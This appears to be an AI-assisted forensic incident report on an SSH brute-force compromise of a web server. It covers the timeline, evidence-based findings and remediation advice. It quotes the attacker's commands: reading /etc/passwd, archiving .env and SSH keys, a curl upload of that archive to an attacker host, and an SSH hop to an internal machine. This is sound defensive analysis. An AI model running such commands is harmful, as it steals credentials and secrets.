All 8 claims accepted. Here is the final incident report.

---

# Incident Report — web01 Compromise

## Executive Summary

The Ubuntu web server `web01` was compromised on **April 13, 2026 at 02:13 UTC** via SSH password brute force. The attacker exfiltrated application secrets and SSH keys and attempted lateral movement to an internal host. No persistent backdoors were installed, but the stolen credentials must be treated as fully compromised.

---

## Timeline of Events

| Time (Apr 13) | Event |
|---|---|
| 02:11:00 | Brute-force attack begins — 46 password attempts against `deploy` from `198.51.100.147` |
| 02:13:15 | Last failed attempt |
| 02:13:22 | **Successful password login** as `deploy` (auth.log line 271) |
| ~02:14–02:20 | Host reconnaissance: `id`, `uname -a`, `cat /etc/passwd`, app directory listing |
| ~02:20–02:25 | Reads `/var/www/shop/.env` (database creds, API keys), then archives `.env`, `config/`, and `~/.ssh/` into `/tmp/.c.tgz` |
| ~02:25–02:30 | **Data exfiltration**: uploads archive via `curl -s -T /tmp/.c.tgz http://198.51.100.147:8000/u` |
| ~02:30 | Deletes staging file (`rm -f /tmp/.c.tgz`) |
| ~02:30–02:37 | Reads `known_hosts`, then SSHs to `10.20.0.31` as `deploy` running `hostname; id` |
| 02:37:42 | Session closes |

---

## Findings

### 1. Initial Access — SSH Brute Force (CONFIRMED, independently verified)
IP `198.51.100.147` targeted only the `deploy` account with 46 failed password attempts at 3-second intervals (lines 225–270 of auth.log), then succeeded on the 47th attempt. The attack was automated (uniform timing, rapid port changes). The `deploy` account had password authentication enabled with a weak/guessable password.

**Confidence: CONFIRMED** — 46 failed attempts and the subsequent successful login are directly observable in auth.log.

### 2. Data Exfiltration (CONFIRMED, evidence-cited)
The attacker exfiltrated three categories of sensitive data:
- **`/var/www/shop/.env`** — application environment file (typically contains database credentials, API keys, encryption keys)
- **`/var/www/shop/config/`** — application configuration directory
- **`/home/deploy/.ssh/`** — SSH private keys (id_ed25519) for the deploy account

These were archived into a hidden file (`/tmp/.c.tgz`) and uploaded to the attacker's server at `http://198.51.100.147:8000/u`.

**Confidence: CONFIRMED** — the exact commands are recorded in `deploy/.bash_history` lines 19–21. The data should be treated as fully compromised.

### 3. Lateral Movement Attempt (INFERENCE)
The attacker used the exfiltrated SSH key to connect to internal host `10.20.0.31` as `deploy` and ran `hostname; id`. This indicates the attacker was mapping the internal network and testing access.

**Confidence: INFERENCE** — the command is in bash_history (line 23), but we cannot determine from web01's evidence alone whether it succeeded or what happened on the target host. The `StrictHostKeyChecking=no` flag suggests the attacker had not connected to this host before.

### 4. No Persistence Installed (CONFIRMED, verified across categories)
The attacker did **not** install any persistence mechanisms on web01. No malicious cron jobs, systemd units, SSH authorized_keys modifications, new user accounts, shell init hooks, library preloads, webshells, or kernel modules were found. The attacker's approach was smash-and-grab: steal credentials and move laterally rather than maintain persistent access on this host.

**Confidence: CONFIRMED** — `find_persistence`, `find_webshells`, and `auth_user_events` all returned clean, verified against cron/systemd/ssh categories.

### 5. Incomplete Anti-Forensics (CONFIRMED, evidence-cited)
The attacker deleted the staging archive (`rm -f /tmp/.c.tgz`) but failed to clear bash history. This left a complete record of all attacker commands, which is the basis for most findings in this report.

**Confidence: CONFIRMED** — the deletion command itself is recorded in the history it failed to clear (line 21).

---

## Background Noise
15 other external IPs each made exactly 1 failed login attempt against common usernames (admin, oracle, test, user, ubuntu) across Apr 10–14. These are typical internet scanning activity, unrelated to the main attack. None of these IPs returned a threat intelligence match.

---

## Immediate Recommendations

1. **Rotate all credentials** in `/var/www/shop/.env` — database passwords, API keys, encryption secrets
2. **Revoke and regenerate** deploy's SSH keys on all hosts, especially `10.20.0.31`
3. **Investigate 10.20.0.31** — the attacker may have gained access there via the stolen SSH key
4. **Disable password authentication** for SSH; require publickey only (all legitimate logins in this log already use publickey)
5. **Implement fail2ban** or equivalent brute-force mitigation — 46 attempts at 3-second intervals should have been blocked
6. **Audit the `deploy` account's password** policy — it was guessed in under 50 attempts